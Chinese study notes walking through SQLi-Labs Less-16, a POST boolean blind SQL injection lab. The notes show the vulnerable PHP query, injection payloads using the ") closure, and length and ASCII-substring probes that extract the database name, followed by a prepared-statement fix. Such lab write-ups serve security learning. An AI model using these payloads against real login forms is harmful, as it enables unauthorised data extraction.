# SQLi-Labs Less-16 POST 括号双引号盲注 通关笔记

> L16 = L15 换了引号 + 加了括号。
>
> 闭合从 `'` 变成 `")`，其他都一样。

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-16 (POST - Blind - Boolian/time Based - Double quotes) |
| 地址 | `http://localhost/sqli-labs/Less-16/` |
| 传参 | POST（`uname` / `passwd`） |
| 类型 | 字符型 + **双引号** + **括号** |
| 回显位 | ❌ 无 |
| 报错输出 | ❌ 无 |
| 唯一信号 | flag.jpg |

---

## 二、后台代码

```php
$uname = '"'.$uname.'"';
$passwd = '"'.$passwd.'"';
$sql="SELECT username, password FROM users
      WHERE username=($uname) and password=($passwd) LIMIT 0,1";
```

**等价于：**

```sql
WHERE username=("$uname") and password=("$passwd")
```

**闭合符 = `")`**

---

## 三、我的解题步骤

### 步骤 1：确认信号

```
uname=1") or 1=1 -- 
passwd=x
```

实测：**出现 flag 图片。**

```
uname=1") and 1=2 -- 
passwd=x
```

实测：**没有图片。**

### 步骤 2：问库名长度

```
uname=1") or length(database())=8 -- 
```

实测：**有 flag**（真）

```
uname=1") or length(database())=9 -- 
```

实测：**无 flag**（假）

### 步骤 3：问每一位

```
uname=1") or ascii(substr(database(),1,1))=115 -- 
uname=1") or ascii(substr(database(),2,1))=101 -- 
```

**得到 `security`。**

---

## 四、原理分析

### 4.1 为什么是 `")` 而不是 `"`

```sql
WHERE username=("1") ...
              └┬┘└┬┘
            双引号 括号
```

**`"` 关字符串，`)` 关括号。**

**两个都要写。**

### 4.2 为什么还是只能用 `or`

**和 L15 一样：`username` 那一半永远假。**

```sql
WHERE username=("1") or 条件 -- ...
        └────┬────┘
           假
```

**必须靠 `or` 让条件生效。**

---

## 五、L15 / L16 对比

| | L15 | **L16** |
| --- | --- | --- |
| 闭合 | `'` | **`")`** |
| 引号 | 单 | **双** |
| 括号 | 无 | **有** |
| 回显位 | 无 | 无 |
| 报错 | 无 | 无 |
| 信号 | flag.jpg | flag.jpg |
| 方法 | 布尔盲注 | 布尔盲注 |

**只差闭合，其余完全一样。**

---

## 六、踩坑

### 坑 1：只写 `"` 不写 `)`

**会报语法错。括号必须补。**

### 坑 2：用 `and`

**恒假，永远看不到 flag。**

### 坑 3：找不到信号

**flag 是图片，要看 HTML。**

### 坑 4：`-- ` 空格

**POST body 里用 `-- `。**

---

## 七、防御

```php
$stmt = $mysqli->prepare(
  "SELECT username, password FROM users WHERE username=? AND password=? LIMIT 0,1");
$stmt->bind_param('ss', $uname, $passwd);
$stmt->execute();
```

---

## 八、总结

| 要点 | 内容 |
| --- | --- |
| 闭合 | `")` |
| 信号 | flag.jpg |
| 关键 | 用 `or`，补 `")` |
| 方法 | 布尔盲注 |

**一句话**：

> **L16 就是 L15 把引号换成双引号、再加个括号。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [OWASP: Blind SQL Injection](https://owasp.org/www-community/attacks/Blind_SQL_Injection)
